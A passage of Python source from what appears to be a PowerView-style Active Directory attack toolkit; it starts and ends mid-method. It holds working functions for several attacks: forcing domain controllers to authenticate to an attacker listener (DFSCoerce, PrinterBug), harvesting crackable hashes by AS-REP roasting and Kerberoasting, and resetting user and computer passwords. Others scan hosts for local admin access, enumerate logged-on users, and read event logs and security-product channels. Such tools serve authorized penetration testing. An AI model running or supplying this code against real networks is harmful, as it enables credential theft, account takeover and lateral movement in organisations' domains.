			logging.debug(f"[Set-DomainUserPassword] Using LDAPS to change {sam_name} password")
			succeed = modifyPassword.ad_modify_password(self.ldap_session, identity_dn, accountpassword, old_password=oldpassword)
			if succeed:
				logging.info(f'[Set-DomainUserPassword] Password has been successfully changed for user {sam_name}')
				return True
			else:
				logging.error(f'[Set-DomainUserPassword] Failed to change password for {sam_name}')
				return False
		else:
			logging.debug(f"[Set-DomainUserPassword] Using SAMR to change {sam_name} password")
			old_hash = getattr(args, 'hash', None)
			old_nt_hash = ''
			old_lm_hash = ''
			if old_hash:
				if ':' in old_hash:
					old_lm_hash, old_nt_hash = old_hash.split(':', 1)
				else:
					old_nt_hash = old_hash
				old_nt_hash = bytes.fromhex(old_nt_hash) if old_nt_hash else b''
				old_lm_hash = bytes.fromhex(old_lm_hash) if old_lm_hash else b''
			try:
				samrobj = SamrObject(connection=self.conn, port=445)
				dce = samrobj.connect(self.dc_ip)
				if oldpassword or old_hash:
					logging.debug(f"[Set-DomainUserPassword] Changing password for {sam_name} using SAMR")
					samrobj.change_password(dce, sam_name, oldpassword or '', accountpassword, old_pwd_hash_nt=old_nt_hash, old_pwd_hash_lm=old_lm_hash)
				else:
					logging.debug(f"[Set-DomainUserPassword] Resetting password for {sam_name} using SAMR")
					domain_handle = samrobj.open_handle(dce)
					samrobj.set_password(dce, domain_handle, sam_name, accountpassword)
				logging.info(f'[Set-DomainUserPassword] Password has been successfully changed for user {sam_name}')
				return True
			except Exception as e:
				logging.error(f'[Set-DomainUserPassword] Failed to change password for {sam_name}: {e}')
				return False

	def set_domaincomputerpassword(self, identity, accountpassword, oldpassword=None, args=None):
		ADWSError = _lazy('ADWSError')
		SamrObject = _lazy('SamrObject')
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.set_domaincomputerpassword(ident, accountpassword, oldpassword=oldpassword, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		entries = self.get_domaincomputer(identity=identity, properties=[
			'distinguishedName',
			'sAMAccountName',
			])
		if len(entries) == 0:
			logging.error(f'[Set-DomainComputerPassword] Computer {identity} not found in domain')
			return False
		elif len(entries) > 1:
			logging.error(f'[Set-DomainComputerPassword] Multiple computers found in domain. Use specific identifier')
			return False
		identity_dn = entries[0]["attributes"]["distinguishedName"]
		sam_name = entries[0]["attributes"]["sAMAccountName"]
		logging.info(f'[Set-DomainComputerPassword] Principal {identity_dn} found in domain')

		if self.conn.use_adws:
			try:
				if oldpassword:
					logging.debug(f"[Set-DomainComputerPassword] Using ADWS ChangePassword for {sam_name}")
					succeed = self.ldap_session.change_password(identity_dn, oldpassword, accountpassword)
				else:
					logging.debug(f"[Set-DomainComputerPassword] Using ADWS SetPassword for {sam_name}")
					succeed = self.ldap_session.set_password(identity_dn, accountpassword)
				if succeed:
					logging.info(f'[Set-DomainComputerPassword] Password has been successfully changed for {sam_name}')
					return True
				else:
					return False
			except ADWSError as e:
				logging.error(f'[Set-DomainComputerPassword] Failed to change password for {sam_name}: {e}')
				return False
		elif self.conn.use_ldaps:
			logging.debug(f"[Set-DomainComputerPassword] Using LDAPS to change {sam_name} password")
			succeed = modifyPassword.ad_modify_password(self.ldap_session, identity_dn, accountpassword, old_password=oldpassword)
			if succeed:
				logging.info(f'[Set-DomainComputerPassword] Password has been successfully changed for {sam_name}')
				return True
			else:
				logging.error(f'[Set-DomainComputerPassword] Failed to change password for {sam_name}')
				return False
		else:
			logging.debug(f"[Set-DomainComputerPassword] Using SAMR to change {sam_name} password")
			old_hash = getattr(args, 'hash', None)
			old_nt_hash = ''
			old_lm_hash = ''
			if old_hash:
				if ':' in old_hash:
					old_lm_hash, old_nt_hash = old_hash.split(':', 1)
				else:
					old_nt_hash = old_hash
				old_nt_hash = bytes.fromhex(old_nt_hash) if old_nt_hash else b''
				old_lm_hash = bytes.fromhex(old_lm_hash) if old_lm_hash else b''
			try:
				samrobj = SamrObject(connection=self.conn, port=445)
				dce = samrobj.connect(self.dc_ip)
				if oldpassword or old_hash:
					logging.debug(f"[Set-DomainComputerPassword] Changing password for {sam_name} using SAMR")
					samrobj.change_password(dce, sam_name, oldpassword or '', accountpassword, old_pwd_hash_nt=old_nt_hash, old_pwd_hash_lm=old_lm_hash)
				else:
					logging.debug(f"[Set-DomainComputerPassword] Resetting password for {sam_name} using SAMR")
					domain_handle = samrobj.open_handle(dce)
					samrobj.set_password(dce, domain_handle, sam_name, accountpassword)
				logging.info(f'[Set-DomainComputerPassword] Password has been successfully changed for {sam_name}')
				return True
			except Exception as e:
				logging.error(f'[Set-DomainComputerPassword] Failed to change password for {sam_name}: {e}')
				return False

	def set_domainobject(self, identity, clear=None, _set=None, append=None, remove=None, searchbase=None, sd_flag=None, args=None):
		operations = [op for op in [_set, clear, append, remove] if op]
		if len(operations) > 1:
			raise ValueError(f"Cannot use multiple operations simultaneously: {', '.join([op_name for op_name, op in zip(['set', 'clear', 'append', 'remove'], [_set, clear, append, remove]) if op])}. Choose one operation.")

		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.set_domainobject(ident, clear=clear, _set=_set, append=append, remove=remove, searchbase=searchbase, sd_flag=sd_flag, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None

		operation = ldap3.MODIFY_REPLACE
		attr_clear = args.clear if hasattr(args,'clear') and args.clear else clear
		attr_set = args.set if hasattr(args, 'set') and args.set else _set
		attr_append = args.append if hasattr(args, 'append') and args.append else append
		attr_remove = args.remove if hasattr(args, 'remove') and args.remove else remove
		attr_key = ""
		attr_val = []

		if attr_clear:
			attr_key = attr_clear

			targetobject = self.get_domainobject(identity=identity, searchbase=searchbase, properties=[attr_clear, "distinguishedName"], sd_flag=sd_flag)
			if len(targetobject) > 1:
				logging.error(f"[Set-DomainObject] More than one identity found. Use distinguishedName instead")
				return False
			elif len(targetobject) == 0:
				logging.error(f"[Set-DomainObject] Identity {identity} not found in domain")
				return False
		elif attr_remove:
			operation = ldap3.MODIFY_DELETE
			attrs = {}

			if isinstance(attr_remove, dict):
				attrs = attr_remove
			else:
				attrs = ini_to_dict(attr_remove)
			
			if not attrs:
				raise ValueError(f"[Set-DomainObject] Parsing {'-Remove' if args.remove else '-Clear'} value failed")
			
			targetobject = self.get_domainobject(identity=identity, searchbase=searchbase, properties=[attrs['attribute'], "distinguishedName"], sd_flag=sd_flag)
			if len(targetobject) > 1:
				logging.error(f"[Set-DomainObject] More than one identity found. Use distinguishedName instead")
				return False
			elif len(targetobject) == 0:
				logging.error(f"[Set-DomainObject] Identity {identity} not found in domain")
				return False
			
			# check if value is a file
			if len(attrs['value']) == 1 and isinstance(attrs['value'][0], str) and not isinstance(attrs['value'][0], bytes) and attrs['value'][0].startswith("@"):
				path = attrs['value'][0].lstrip("@")
				try:
					logging.debug("[Set-DomainObject] Reading from file")
					attrs['value'][0] = read_file(path, mode ="rb")
				except Exception as e:
					logging.error("[Set-DomainObject] %s" % str(e))
					return

			attr_key = attrs['attribute']
			attr_val = attrs['value']
		else:
			attrs = {}

			if attr_set:
				if isinstance(attr_set, dict):
					attrs = attr_set
				else:
					attrs = ini_to_dict(attr_set)
			elif attr_append:
				if isinstance(attr_append, dict):
					attrs = attr_append
				else:
					attrs = ini_to_dict(attr_append)

			if not attrs:
				raise ValueError(f"[Set-DomainObject] Parsing {'-Set' if args.set else '-Append'} value failed")
			targetobject = self.get_domainobject(identity=identity, searchbase=searchbase, properties=[attrs['attribute'], "distinguishedName"], sd_flag=sd_flag, no_cache=True)
			if len(targetobject) > 1:
				logging.error(f"[Set-DomainObject] More than one identity found. Use distinguishedName instead")
				return False
			elif len(targetobject) == 0:
				logging.error(f"[Set-DomainObject] Identity {identity} not found in domain")
				return False

			# check if value is a file
			if isinstance(attrs['value'], list) and len(attrs['value']) == 1 and isinstance(attrs['value'][0], str) and not isinstance(attrs['value'][0], bytes) and attrs['value'][0].startswith("@"):
				path = attrs['value'][0].lstrip("@")
				try:
					logging.debug("[Set-DomainObject] Reading from file")
					attrs['value'][0] = read_file(path, mode ="rb")
				except Exception as e:
					logging.error("[Set-DomainObject] %s" % str(e))
					return

			if attr_append:
				if not targetobject[0]["attributes"].get(attrs['attribute']):
					logging.warning(f"[Set-DomainObject] {attrs['attribute']} property not found in target identity")
					logging.warning(f"[Set-DomainObject] Attempting to force add attribute {attrs['attribute']} to target object")
					return self.set_domainobject(identity, 
												_set={
													'attribute': attrs['attribute'],
													'value': attrs['value'],
												},
												searchbase=searchbase,
												sd_flag=sd_flag
												)

				temp_list = []
				if isinstance(targetobject[0]["attributes"][attrs['attribute']], str):
					if len(targetobject[0]["attributes"][attrs['attribute']].strip()) != 0:
						temp_list.append(targetobject[0]["attributes"][attrs['attribute']])
				elif isinstance(targetobject[0]["attributes"][attrs['attribute']], int):
					temp_list.append(targetobject[0]["attributes"][attrs['attribute']])
				elif isinstance(targetobject[0]["attributes"][attrs['attribute']], list):
					temp_list = targetobject[0]["attributes"][attrs['attribute']]

				#In case the value a Distinguished Name we retransform it into a list to append it
				if is_dn(str(attrs['value'])):
					attrs['value'] = list(set(list(attrs['value'].split('\n') + temp_list)))
				else:
					attrs['value'] = list(set(attrs['value'] + temp_list))
			elif attr_set:
				#In case the value is a Distinguished Name
				if not is_dn(str(attrs['value'])):
					if isinstance(attrs['value'], int):
						attrs['value'] = [attrs['value']]
					else:
						attrs['value'] = list(set(attrs['value']))

			attr_key = attrs['attribute']
			attr_val = attrs['value']
		
		# if the attribute is a UAC flag and check if not a digit, we need to convert the value to a numeric value
		if attr_key and attr_key.lower() == 'useraccountcontrol' and attr_val:
			if isinstance(attr_val, list):
				if len(attr_val) > 0 and not isinstance(attr_val[0], int) and not (isinstance(attr_val[0], str) and attr_val[0].isdigit()):
					attr_val = UAC.parse_uac_namestrings_to_value(attr_val)
			else:
				if not isinstance(attr_val, int) and not (isinstance(attr_val, str) and attr_val.isdigit()):
					attr_val = UAC.parse_uac_namestrings_to_value(attr_val)

		succeeded = self.ldap_session.modify(targetobject[0]["attributes"]["distinguishedName"], {
											 attr_key:[
												(operation,attr_val)
											 ]
											}, controls=security_descriptor_control(sdflags=sd_flag) if sd_flag else None)

		if not succeeded:
			logging.error(f"[Set-DomainObject] Failed to modify attribute {attr_key} for {targetobject[0]['attributes']['distinguishedName']}")
		else:
			logging.info(f'[Set-DomainObject] Success! modified attribute {attr_key} for {targetobject[0]["attributes"]["distinguishedName"]}')

		return succeeded

	def set_domainobjectdn(self, identity, destination_dn, searchbase=None, sd_flag=None, args=None):
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.set_domainobjectdn(ident, destination_dn, searchbase=searchbase, sd_flag=sd_flag, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None

		# verify if the identity exists
		targetobject = self.get_domainobject(identity=identity, searchbase=searchbase, properties=['distinguishedName'], sd_flag=sd_flag)
		if len(targetobject) > 1:
			logging.error(f"[Set-DomainObjectDN] More than one {identity} object found in domain. Try using distinguishedName instead")
			return False
		elif len(targetobject) == 0:
			logging.error(f"[Set-DomainObjectDN] {identity} not found in domain")
			return False

		# verify if the destination_dn exists
		new_dn = self.get_domainobject(identity=destination_dn, searchbase=searchbase, properties=['distinguishedName'])
		if not new_dn:
			logging.error(f"[Set-DomainObjectDN] Object {destination_dn} not found in domain")
			return False
		
		# set the object new dn
		if isinstance(targetobject, list):
			targetobject_dn = targetobject[0]["attributes"]["distinguishedName"]
		else:
			targetobject_dn = targetobject["attributes"]["distinguishedName"]

		logging.debug(f"[Set-DomainObjectDN] Modifying {targetobject_dn} object dn to {destination_dn}")

		relative_dn = "+".join(safe_rdn(targetobject_dn))

		succeeded = self.ldap_session.modify_dn(targetobject_dn, relative_dn, new_superior=destination_dn)
		if not succeeded:
			logging.error(self.ldap_session.result['message'] if self.args.debug else f"[Set-DomainObjectDN] Failed to modify, view debug message with --debug")
		else:
			logging.info(f'[Set-DomainObject] Success! modified new dn for {targetobject_dn}')

		return succeeded

	def invoke_dfscoerce(self, target=None, listener=None, args=None):
		MSRPC_UUID_DFSNM = _lazy('MSRPC_UUID_DFSNM')
		NetrDfsRemoveStdRoot = _lazy('NetrDfsRemoveStdRoot')
		entry = {}
		target = target if target else (args.target if args else None)
		target = self._resolve_host(target)
		if not target:
			return
		listener = listener if listener else (args.listener if args else None)

		if not listener:
			logging.error("[Invoke-DFSCoerce] Listener IP is required")
			return
			
		if not target:
			logging.error("[Invoke-DFSCoerce] Target domain is required")
			return

		entry['attributes'] = {
			'Target': target,
			'Listener': listener,
		}
			
		stringBinding = f"ncacn_np:{target}[\\pipe\\netdfs]"
		dce = self.conn.connectRPCTransport(host=target, stringBindings=stringBinding, interface_uuid=MSRPC_UUID_DFSNM)

		if dce is None:
			logging.error("[Invoke-DFSCoerce] Failed to connect to %s" % (target))
			return

		logging.debug("[Invoke-DFSCoerce] Connected to %s" % (target))

		try:
			request = NetrDfsRemoveStdRoot()
			request['ServerName'] = '%s\x00' % listener
			request['RootShare'] = 'test\x00'
			request['ApiFlags'] = 1
			if self.args.stack_trace:
				request.dump()
			resp = dce.request(request)
		except Exception as e:
			entry['attributes']['Status'] = 'Might work?'
			entry['attributes']['Response'] = str(e)
			logging.error("[Invoke-DFSCoerce] %s" % (str(e)))
			return [entry]
		
		logging.debug("[Invoke-DFSCoerce] Triggered RPC backconnect, this may or may not have worked")
		logging.debug("[Invoke-DFSCoerce] Disconnecting from %s" % (target))
		dce.disconnect()

		entry['attributes']['Status'] = 'Success'
		return [entry]

	def invoke_printerbug(self, target=None, listener=None, args=None):
		# https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py
		NULL = _lazy('NULL')
		rprn = _lazy('rprn')
		entry = {}
		target = target if target else (args.target if args else None)
		target = self._resolve_host(target)
		if not target:
			return
		listener = listener if listener else (args.listener if args else None)

		if not listener:
			logging.error("[Invoke-PrinterBug] Listener IP [-Listener] is required")
			return
			
		if not target:
			logging.error("[Invoke-PrinterBug] Target domain [-Target] is required")
			return
		
		entry['attributes'] = {
			'Target': target,
			'Listener': listener,
		}
			
		stringBinding = f"ncacn_np:{target}[\\pipe\\spoolss]"
		dce = self.conn.connectRPCTransport(host=target, stringBindings=stringBinding, interface_uuid = rprn.MSRPC_UUID_RPRN)

		if dce is None:
			logging.error("[Invoke-PrinterBug] Failed to connect to %s" % (target))
			return
			
		logging.debug("[Invoke-PrinterBug] Connected to %s" % (target))

		try:
			resp = rprn.hRpcOpenPrinter(dce, '\\\\%s\x00' % target)
		except Exception as e:
			entry['attributes']['Status'] = 'Failed'
			if str(e).find('Broken pipe') >= 0:
				logging.error('[Invoke-PrinterBug] Connection failed - skipping host!')
				return [entry]
			elif str(e).upper().find('ACCESS_DENIED'):
				logging.error('[Invoke-PrinterBug] Access denied - RPC call was denied')
				dce.disconnect()
				return [entry]
			else:
				logging.error('[Invoke-PrinterBug] %s' % (str(e)))
				return [entry]

		if resp:
			logging.debug('[Invoke-PrinterBug] Got handle')
		
		request = rprn.RpcRemoteFindFirstPrinterChangeNotificationEx()
		request['hPrinter'] =  resp['pHandle']
		request['fdwFlags'] =  rprn.PRINTER_CHANGE_ADD_JOB
		request['pszLocalMachine'] =  '\\\\%s\x00' % listener
		request['pOptions'] =  NULL
		if self.args.stack_trace:
			request.dump()

		try:
			resp = dce.request(request)
		except Exception as e:
			entry['attributes']['Status'] = 'Might work?'
			entry['attributes']['Response'] = str(e)
			logging.debug('[Invoke-PrinterBug] %s' % (str(e)))
			return [entry]

		logging.debug('[Invoke-PrinterBug] Triggered RPC backconnect, this may or may not have worked')
		logging.debug('[Invoke-PrinterBug] Disconnecting from %s' % (target))
		dce.disconnect()

		entry['attributes']['Status'] = 'Success'
		return [entry]

	def invoke_asreproast(self, identity=None, searchbase=None, args=None, no_cache=False):
		ASREProast = _lazy('ASREProast')
		if identity is None and hasattr(args, 'identity') and args.identity:
			identity = args.identity
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		identity = self._resolve_identity_values(identity, args) or None

		setattr(args, 'preauthnotrequired', True)
		users = self.get_domainuser(
			identity=identity,
			searchbase=searchbase,
			no_cache=no_cache,
			properties=['sAMAccountName', 'memberOf'],
			args=args
		)
		logging.debug("[Invoke-ASREPRoast] Found %d users with preauthnotrequired enabled" % (len(users)))

		# Resolve the actual target domain name and KDC for cross-domain AS-REP roasting
		target_kdc_ip = self.dc_ip
		target_domain_name = self.domain
		if hasattr(args, 'server') and args.server:
			from powerview.utils.helpers import is_ipaddress
			target_kdc_ip = args.server
			# If server is an IP, resolve the actual domain name from the LDAP rootDSE
			if is_ipaddress(args.server):
				if hasattr(self, 'root_dn') and self.root_dn:
					target_domain_name = self.root_dn.replace('DC=', '').replace(',', '.').lower()
				else:
					target_domain_name = self.conn.get_domain() or self.domain
			else:
				target_domain_name = args.server

		entries = []
		for user in users:
			samaccountname = user.get("attributes").get("sAMAccountName")
			if not samaccountname:
				logging.debug("[Invoke-ASREPRoast] No sAMAccountName found for %s" % (user.get("attributes").get("dn")))
				continue
			asreproast = ASREProast(self)
			# Override domain and KDC for cross-domain roasting
			asreproast._ASREProast__domain = target_domain_name
			asreproast._ASREProast__kdcIP = target_kdc_ip
			try:
				ticket = asreproast.request(samaccountname)
			except Exception as e:
				logging.warning(f"[Invoke-ASREPRoast] Failed for {samaccountname}: {e}")
				ticket = None
			user['attributes']["Hash"] = ticket if ticket and 'attributes' in user.keys() else None
			entries.append(user)
		return entries

	def invoke_kerberoast(self, identity=None, target_domain=None, opsec=False, searchbase=None, args=None, no_cache=False):
		GetUserSPNs = _lazy('GetUserSPNs')
		if identity is None and hasattr(args, 'identity') and args.identity:
			identity = args.identity
		target_domain = args.server if hasattr(args, 'server') and args.server else target_domain
		opsec = args.opsec if hasattr(args, 'opsec') and args.opsec else opsec
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		identity = self._resolve_identity_values(identity, args) or None
		setattr(args, 'spn', True)
		setattr(args, 'enabled', True)

		entries = self.get_domainuser(
			identity=identity,
			searchbase=searchbase,
			no_cache=no_cache,
			properties=['sAMAccountName', 'memberOf', 'servicePrincipalName'],
			args=args
		)
		if len(entries) == 0:
			logging.debug("[Invoke-Kerberoast] No identity found")
			return []

		if target_domain:
			target_domain = args.server
		else:
			target_domain = self.domain

		# Resolve actual domain names for cross-domain kerberoasting
		from powerview.utils.helpers import is_ipaddress
		actual_user_domain = self.domain
		actual_target_domain = target_domain
		if is_ipaddress(actual_user_domain) and hasattr(self, 'root_dn') and self.root_dn:
			actual_target_domain = self.root_dn.replace('DC=', '').replace(',', '.').lower()
		if is_ipaddress(actual_target_domain) and hasattr(self, 'root_dn') and self.root_dn:
			actual_target_domain = self.root_dn.replace('DC=', '').replace(',', '.').lower()
		# If we have a parent powerview, use its domain as the user domain
		if self._parent_powerview:
			actual_user_domain = self._parent_powerview.domain

		# For cross-domain, use parent's TGT (authenticated to home domain)
		tgt = None
		if self._parent_powerview:
			tgt = self._parent_powerview.conn.get_TGT()
		if not tgt:
			tgt = self.conn.get_TGT()

		kdc_options = None
		enctype = None
		if opsec:
			enctype = 18 # aes
			kdc_options = "0x40810000"

		userspn = GetUserSPNs(self.username, self.password, actual_user_domain, actual_target_domain, self.args, identity=identity, options=kdc_options, encType=enctype, TGT=tgt)
		entries = userspn.run(entries)
		return entries if entries is not None else []

	def find_localadminaccess(self, computer=None, username=None, password=None, domain=None, nthash=None, lmhash=None, no_cache=False, no_resolve=False, args=None):
		import concurrent.futures
		computer = args.computer if hasattr(args, 'computer') and args.computer else computer
		no_resolve = args.no_resolve if hasattr(args, 'no_resolve') and args.no_resolve else no_resolve
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)

		if username and not (password or lmhash or nthash):
			logging.error("[Find-LocalAdminAccess] Password or hash is required when specifying a username")
			return

		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		max_threads = 20
		def resolve_host(entry):
			try:
				if is_ipaddress(entry):
					return {'address': entry, 'hostname': entry}
				if not is_valid_fqdn(entry):
					entry = f"{entry}.{self.domain}"
				if no_resolve or self.use_kerberos:
					logging.debug(f"[Find-LocalAdminAccess] Skipping IP resolution for {entry}")
					ip = entry
				else:
					ip = host2ip(entry, self.nameserver, 3, use_system_ns=self.use_system_nameserver, no_prompt=True)
				if not ip:
					return None
				return {
					'address': ip,
					'hostname': entry
				}
			except Exception:
				return None
		candidate_hosts = []
		if computer:
			candidate_hosts.append(computer.lower())
		else:
			entries = self.get_domaincomputer(properties=['dnsHostName'], no_cache=no_cache)
			for entry in entries:
				dnshostname = entry.get('attributes', {}).get('dNSHostName', '')
				if isinstance(dnshostname, list):
					dnshostname = dnshostname[0] if dnshostname else ''
				dnshostname = dnshostname.lower()
				if dnshostname:
					candidate_hosts.append(dnshostname)
		results = []
		current_username = username or self.conn.username
		current_password = password or self.conn.password
		current_domain = domain or self.conn.get_domain()
		current_lmhash = lmhash or self.conn.lmhash
		current_nthash = nthash or self.conn.nthash
		def check_admin(raw_host):
			try:
				ent = resolve_host(raw_host)
				if not ent:
					return None

				smbconn = self.conn.init_smb_session(
					ent['address'] if is_ipaddress(ent['address']) else ent['hostname'],
					username=current_username,
					password=current_password,
					domain=current_domain,
					lmhash=current_lmhash,
					nthash=current_nthash,
					show_exceptions=False
				)

				if not smbconn:
					logging.debug(f"[Find-LocalAdminAccess] Failed SMB connection to {ent['hostname']}")
					return None
					
				smbconn.connectTree("C$")
				return {
					'attributes': {
						'Address': ent['address'],
						'Hostname': ent['hostname'],
						'Username': current_username,
					}
				}
			except Exception as e:
				logging.debug(f"[Find-LocalAdminAccess] Failed to connect/check admin on {raw_host}: {str(e)}")
				return None
		with concurrent.futures.ThreadPoolExecutor(max_workers=max_threads) as executor:
			future_to_host = {executor.submit(check_admin, host): host for host in candidate_hosts}
			for future in concurrent.futures.as_completed(future_to_host):
				res = future.result()
				if res:
					results.append(res)
		return results

	def get_regloggedon(self, computer_name, port=445, args=None):
		RemoteOperations = _lazy('RemoteOperations')
		entries = list()
		computer_name = self._resolve_host(computer_name)
		if not computer_name:
			return

		_rrp = RemoteOperations(
			connection = self.conn,
			port = port
		)
		dce = _rrp.connect(computer_name)

		if not dce:
			logging.error("[Get-RegLoggedOn] Failed to connect to %s" % (computer_name))
			return

		users = _rrp.query_logged_on(dce)
		logging.debug("[Get-RegLoggedOn] Found {} logged on user(s)".format(len(users)))
		for user_sid in users:
			entry = dict({
				"attributes": {
					"ComputerName": computer_name,
					"UserSID": None,
					"UserName": None,
					"UserDomain": None
				}
			})
			entry["attributes"]["UserSID"] = user_sid
			username = self.convertfrom_sid(user_sid)
			if username != user_sid:
				userdomain, username = username.split("\\")
				entry["attributes"]["UserDomain"] = userdomain
				entry["attributes"]["UserName"] = username
			entries.append(entry)

		return entries

	def get_netloggedon(self, computer_name, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		wkst = _lazy('wkst')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)

		if username and not (password or lmhash or nthash):
			logging.error("[Get-NetLoggedOn] Password or hash is required when specifying a username")
			return

		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\wkssvc]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\wkssvc]', 'set_host': True},
		}

		computer_name = self._resolve_host(computer_name)
		if not computer_name:
			return

		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % computer_name
		
		# Call connectRPCTransport with all parameters - the method will use the current
		# user credentials for any parameters that are None or empty
		dce = self.conn.connectRPCTransport(
			host=computer_name,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			stringBindings=stringBinding,
			interface_uuid=wkst.MSRPC_UUID_WKST
		)
		
		if not dce:
			logging.error("[Get-NetLoggedOn] Failed to connect to %s" % (computer_name))
			return

		try:
			try:
				resp = wkst.hNetrWkstaUserEnum(dce, 1)
			except Exception as e:
				if 'BROKEN PIPE' in str(e).upper():
					# The connection timed-out. Let's try to bring it back next round
					logging.error('[Get-NetLoggedOn] Connection failed - skipping host!')
					return
				elif 'ACCESS_DENIED' in str(e).upper():
					# We're not admin, bye
					logging.error('[Get-NetLoggedOn] Access denied - you must be admin to enumerate sessions this way')
					return
				else:
					raise
			
			try:
				entries = []
				users = set()

				computer_addr = host2ip(computer_name, self.nameserver, 3, use_system_ns=self.use_system_nameserver)
				for i in resp['UserInfo']['WkstaUserInfo']['Level1']['Buffer']:
					if i['wkui1_username'][-2] == '$':
						continue
					users.add((computer_addr, i['wkui1_logon_domain'][:-1], i['wkui1_username'][:-1], i['wkui1_oth_domains'][:-1], i['wkui1_logon_server'][:-1]))
				for user in list(users):
					entries.append({
						"attributes": {
							"UserName": user[2],
							"LogonDomain": user[1],
							"AuthDomains": user[3],
							"LogonServer": user[4],
							"ComputerName": user[0],
						}
					})
			except IndexError:
				logging.info('[Get-NetLoggedOn] No sessions found!')

			return entries
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

	def get_eventlog(self, computer_name, username=None, password=None, domain=None, lmhash=None, nthash=None, args=None):
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)
		if username and not (password or lmhash or nthash):
			logging.error("[Get-EventLog] Password or hash is required when specifying a username")
			return

		computer_name = self._resolve_host(computer_name)
		if not computer_name:
			return

		eq = self.conn.connectEVEN6(computer_name, username=username, password=password, domain=domain, lmhash=lmhash, nthash=nthash)
		if not eq:
			logging.error(f"[Get-EventLog] Failed to connect to {computer_name}")
			return

		try:
			channel = args.channel if hasattr(args, 'channel') and args.channel else "Security"
			event_ids = args.event_id if hasattr(args, 'event_id') and args.event_id else [4624]
			max_events = args.max_events if hasattr(args, 'max_events') and args.max_events else 100
			newest_first = args.newest_first if hasattr(args, 'newest_first') else True
			logon_types = args.logon_type if hasattr(args, 'logon_type') and args.logon_type else None
			target_user = args.target_user if hasattr(args, 'target_user') and args.target_user else None
			use_export = args.export if hasattr(args, 'export') and args.export else False
			raw = args.raw if hasattr(args, 'raw') and args.raw else False

			xpath = eq.build_xpath_query(event_ids=event_ids, logon_types=logon_types, target_user=target_user)
			logging.debug(f"[Get-EventLog] Channel: {channel}, XPath: {xpath}, Max: {max_events}")

			if use_export:
				xml_strings = eq.export_events(
					channel=channel, xpath=xpath, host=computer_name, max_events=max_events,
					username=username, password=password, domain=domain, lmhash=lmhash, nthash=nthash
				)
				entries = []
				for xml_str in xml_strings:
					normalized = eq.normalize_event(xml_str, raw=raw)
					if normalized:
						entries.append({"attributes": normalized})
			else:
				raw_events = eq.query_events(channel=channel, xpath=xpath, max_events=max_events, newest_first=newest_first)
				entries = []
				for raw_data in raw_events:
					xml_str = eq.parse_event_xml(raw_data)
					if xml_str:
						normalized = eq.normalize_event(xml_str, raw=raw)
						if normalized:
							entries.append({"attributes": normalized})

			return entries
		finally:
			eq.disconnect()

	def _extract_alt_creds(self, username, password, domain, lmhash, nthash, args):
		"""Extract alternate credentials from args, overriding None values."""
		if args:
			if username is None and hasattr(args, 'username') and args.username:
				username = args.username
			if password is None and hasattr(args, 'password') and args.password:
				password = args.password
			if nthash is None and hasattr(args, 'nthash') and args.nthash:
				nthash = args.nthash
			if lmhash is None and hasattr(args, 'lmhash') and args.lmhash:
				lmhash = args.lmhash
			if domain is None and hasattr(args, 'domain') and args.domain:
				domain = args.domain
		return username, password, domain, lmhash, nthash

	def get_eventlogchannel(self, computer_name, username=None, password=None, domain=None, lmhash=None, nthash=None, args=None):
		EDR = _lazy('EDR')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)
		if username and not (password or lmhash or nthash):
			logging.error("[Get-EventLogChannel] Password or hash is required when specifying a username")
			return

		computer_name = self._resolve_host(computer_name)
		if not computer_name:
			return

		eq = self.conn.connectEVEN6(computer_name, username=username, password=password, domain=domain, lmhash=lmhash, nthash=nthash)
		if not eq:
			logging.error(f"[Get-EventLogChannel] Failed to connect to {computer_name}")
			return

		try:
			channels = eq.list_channels()
			entries = []
			edr = EDR()
			for ch in sorted(channels):
				attrs = {"Channel": ch}
				hits = edr.classify(ch)
				if hits:
					attrs["Product"] = list(hits.values())
				entries.append({"attributes": attrs})
			return entries
		finally:
			eq.disconnect()

	def get_eventlogpublisher(self, computer_name, username=None, password=None, domain=None, lmhash=None, nthash=None, args=None):
		EDR = _lazy('EDR')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)
		if username and not (password or lmhash or nthash):
			logging.error("[Get-EventLogPublisher] Password or hash is required when specifying a username")
			return

		computer_name = self._resolve_host(computer_name)
		if not computer_name:
			return

		eq = self.conn.connectEVEN6(computer_name, username=username, password=password, domain=domain, lmhash=lmhash, nthash=nthash)
		if not eq:
			logging.error(f"[Get-EventLogPublisher] Failed to connect to {computer_name}")
			return

		try:
			publishers = eq.list_publishers()
			entries = []
			edr = EDR()
			for pub in sorted(publishers):
				attrs = {"Publisher": pub}
				hits = edr.classify(pub)
				if hits:
					attrs["Product"] = list(hits.values())
				entries.append({"attributes": attrs})
